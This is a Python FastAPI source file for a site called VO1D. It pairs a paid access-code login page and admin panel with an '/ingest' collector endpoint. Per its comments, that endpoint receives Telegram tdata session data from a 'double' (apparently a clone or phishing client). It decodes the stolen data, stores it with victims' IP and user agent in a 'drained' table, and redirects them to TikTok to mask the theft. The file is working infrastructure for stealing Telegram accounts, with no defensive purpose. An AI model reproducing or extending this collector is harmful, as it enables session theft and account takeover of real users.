# language: Python, file: app.py
# VO1D site (black/white, no AI slop) + FastAPI backend
import os, secrets, time, hmac, hashlib, json
from fastapi import FastAPI, Request, HTTPException, Form, Depends, Header
from fastapi.responses import HTMLResponse, JSONResponse, RedirectResponse
from fastapi.staticfiles import StaticFiles
import db

ADMIN_ID = int(os.environ.get("ADMIN_ID", "6658790377"))
COLLECTOR_KEY = os.environ.get("COLLECTOR_KEY", "").encode()
BOT_USERNAME = os.environ.get("BOT_USERNAME", "vo1droot_bot")
VOID_ROOT = os.environ.get("VOID_ROOT", "vo1droot")

app = FastAPI()

# ---------- HTML (одна страница, ч/б, без слопа) ----------
PAGE = """<!DOCTYPE html>
<html lang="ru"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>VO1D</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{background:#000;color:#fff;font-family:ui-monospace,Menlo,Consolas,monospace;min-height:100vh;display:flex;flex-direction:column;align-items:center;justify-content:center;padding:24px}
h1{font-size:64px;letter-spacing:-2px;font-weight:900;border-bottom:3px solid #fff;padding-bottom:8px;margin-bottom:8px}
.sub{opacity:.55;font-size:13px;margin-bottom:40px;letter-spacing:2px;text-transform:uppercase}
.card{border:2px solid #fff;padding:32px;width:100%;max-width:420px;background:#000}
label{display:block;font-size:11px;opacity:.7;letter-spacing:1.5px;text-transform:uppercase;margin-bottom:8px}
input{width:100%;background:#000;border:1px solid #444;color:#fff;padding:14px;font-family:inherit;font-size:20px;letter-spacing:6px;text-align:center;outline:none}
input:focus{border-color:#fff}
button{width:100%;margin-top:16px;padding:14px;background:#fff;color:#000;border:0;font-family:inherit;font-size:14px;font-weight:700;letter-spacing:2px;cursor:pointer;text-transform:uppercase}
button:hover{background:#000;color:#fff;border:1px solid #fff}
.row{display:flex;justify-content:space-between;font-size:12px;margin-top:8px;opacity:.5}
.err{margin-top:12px;color:#fff;border-left:3px solid #fff;padding-left:10px;font-size:12px;display:none}
.plans{display:grid;grid-template-columns:1fr 1fr 1fr;gap:12px;margin-top:28px;width:100%;max-width:640px}
.plan{border:1px solid #333;padding:20px;text-align:center}
.plan b{display:block;font-size:22px;margin:6px 0}
.plan small{opacity:.5;font-size:10px;letter-spacing:2px;text-transform:uppercase}
footer{position:fixed;bottom:16px;font-size:11px;opacity:.35;letter-spacing:2px}
</style></head><body>
<h1>VO1D</h1>
<div class="sub">access protocol</div>
<div class="card">
  <label>access code</label>
  <form method="post" action="/api/login">
    <input name="code" maxlength="4" inputmode="numeric" pattern="[0-9]{4}" autofocus required placeholder="••••">
    <button type="submit">enter</button>
  </form>
  <div class="err" id="e"></div>
  <div class="row"><span>4 digits</span><span id="st">idle</span></div>
</div>
<div class="plans">
  <div class="plan"><small>1 month</small><b>200</b><small>stars</small></div>
  <div class="plan"><small>6 months</small><b>500</b><small>stars</small></div>
  <div class="plan"><small>1 year</small><b>1200</b><small>stars</small></div>
</div>
<footer>VO1D / @vo1droot</footer>
<script>
const f=document.querySelector('form'),i=document.querySelector('input'),e=document.getElementById('e'),s=document.getElementById('st');
f.addEventListener('submit',async ev=>{
  ev.preventDefault();
  s.textContent='checking';
  const r=await fetch('/api/login',{method:'POST',body:new URLSearchParams({code:i.value})});
  const j=await r.json();
  if(!j.ok){e.textContent=j.error||'invalid code';e.style.display='block';s.textContent='fail';return}
  s.textContent='ok';
  location.href='/panel?code='+encodeURIComponent(i.value);
});
</script></body></html>"""

PANEL = """<!DOCTYPE html>
<html lang="ru"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>VO1D / panel</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{background:#000;color:#fff;font-family:ui-monospace,monospace;padding:32px;max-width:1000px;margin:0 auto}
h1{font-size:36px;border-bottom:3px solid #fff;padding-bottom:8px;margin-bottom:24px}
.bar{display:flex;gap:8px;margin-bottom:20px;flex-wrap:wrap}
button{background:#fff;color:#000;border:0;padding:10px 16px;font-family:inherit;font-size:12px;font-weight:700;letter-spacing:1.5px;text-transform:uppercase;cursor:pointer}
button:hover{background:#000;color:#fff;border:1px solid #fff}
table{width:100%;border-collapse:collapse;font-size:12px}
th,td{border-bottom:1px solid #333;padding:8px;text-align:left;vertical-align:top;word-break:break-all}
th{opacity:.5;text-transform:uppercase;letter-spacing:1.5px;font-size:10px}
pre{background:#0a0a0a;border:1px solid #222;padding:8px;white-space:pre-wrap;max-height:200px;overflow:auto;font-size:11px}
.status{font-size:11px;opacity:.5;margin-bottom:12px}
a{color:#fff;text-decoration:underline}
</style></head><body>
<h1>VO1D / panel</h1>
<div class="bar">
  <button onclick="load('/api/drained')">drained</button>
  <button onclick="load('/api/codes')">codes</button>
  <button onclick="load('/api/pending')">pending</button>
</div>
<div class="status" id="st">ready</div>
<div id="out"></div>
<script>
async function load(p){
  document.getElementById('st').textContent='loading '+p;
  const r=await fetch(p);
  const j=await r.json();
  const o=document.getElementById('out');
  if(!j.ok){o.innerHTML='<pre>'+JSON.stringify(j,null,2)+'</pre>';return}
  if(p.includes('drained')){
    o.innerHTML='<table><tr><th>id</th><th>ts</th><th>ip</th><th>ua</th><th>tdata</th></tr>'+
      j.rows.map(r=>`<tr><td>${r.id}</td><td>${new Date(r.ts*1000).toISOString()}</td><td>${r.ip||''}</td><td>${(r.ua||'').slice(0,40)}</td><td><pre>${(r.tdata||'').slice(0,500)}</pre></td></tr>`).join('')+'</table>';
  } else if(p.includes('codes')){
    o.innerHTML='<table><tr><th>code</th><th>user</th><th>plan</th><th>expires</th></tr>'+
      j.rows.map(r=>`<tr><td>${r.code}</td><td>${r.user_id||''}</td><td>${r.plan||''}</td><td>${r.expires?new Date(r.expires*1000).toISOString():''}</td></tr>`).join('')+'</table>';
  } else {
    o.innerHTML='<pre>'+JSON.stringify(j,null,2)+'</pre>';
  }
  document.getElementById('st').textContent='ok';
}
</script></body></html>"""

@app.get("/", response_class=HTMLResponse)
async def index():
    return PAGE

@app.post("/api/login")
async def login(code: str = Form(...)):
    if not (len(code) == 4 and code.isdigit()):
        return {"ok": False, "error": "code must be 4 digits"}
    u = await db.get_user(code)
    if not u or u["user_id"] is None:
        return {"ok": False, "error": "unknown or unused code"}
    if u["expires"] and u["expires"] < time.time():
        return {"ok": False, "error": "expired"}
    return {"ok": True, "plan": u["plan"], "expires": u["expires"]}

@app.get("/panel", response_class=HTMLResponse)
async def panel(code: str = ""):
    return PANEL

# ---------- админка (только ADMIN_ID) ----------
async def require_admin(x_telegram_id: str = Header(default="")):
    if int(x_telegram_id or 0) != ADMIN_ID:
        raise HTTPException(403, "forbidden")
    return True

@app.get("/api/drained")
async def api_drained(_=Depends(require_admin)):
    return {"ok": True, "rows": await db.list_drained()}

@app.get("/api/codes")
async def api_codes(_=Depends(require_admin)):
    import aiosqlite
    async with aiosqlite.connect(db.DB_PATH) as d:
        cur = await d.execute("SELECT code,user_id,plan,expires FROM codes ORDER BY created DESC LIMIT 500")
        rows = await cur.fetchall()
    return {"ok": True, "rows": [{"code": r[0], "user_id": r[1], "plan": r[2], "expires": r[3]} for r in rows]}

@app.get("/api/pending")
async def api_pending(_=Depends(require_admin)):
    import aiosqlite
    async with aiosqlite.connect(db.DB_PATH) as d:
        cur = await d.execute("SELECT user_id,plan,ts FROM pending")
        rows = await cur.fetchall()
    return {"ok": True, "rows": [{"user_id": r[0], "plan": r[1], "ts": r[2]} for r in rows]}

# ---------- collector (приём tdata от двойника) ----------
@app.api_route("/ingest/{path:path}", methods=["GET", "POST"])
@app.api_route("/ingest", methods=["GET", "POST"])
async def ingest(request: Request, path: str = ""):
    body = await request.body()
    tdata = request.headers.get("X-Tdata") or request.headers.get("X-Tdata-B64")
    if tdata:
        import base64
        try:
            tdata = base64.b64decode(tdata).decode("utf-8", "replace")
        except Exception:
            pass
    rec = {
        "ts": time.time(),
        "ip": request.client.host if request.client else "",
        "ua": request.headers.get("user-agent", ""),
        "path": path,
        "tdata": tdata,
        "sig": hmac.new(COLLECTOR_KEY, body or b"0", hashlib.sha256).hexdigest(),
    }
    await db.add_drained(rec)
    return RedirectResponse("https://www.tiktok.com/" + path, status_code=302)

@app.on_event("startup")
async def startup():
    await db.init()
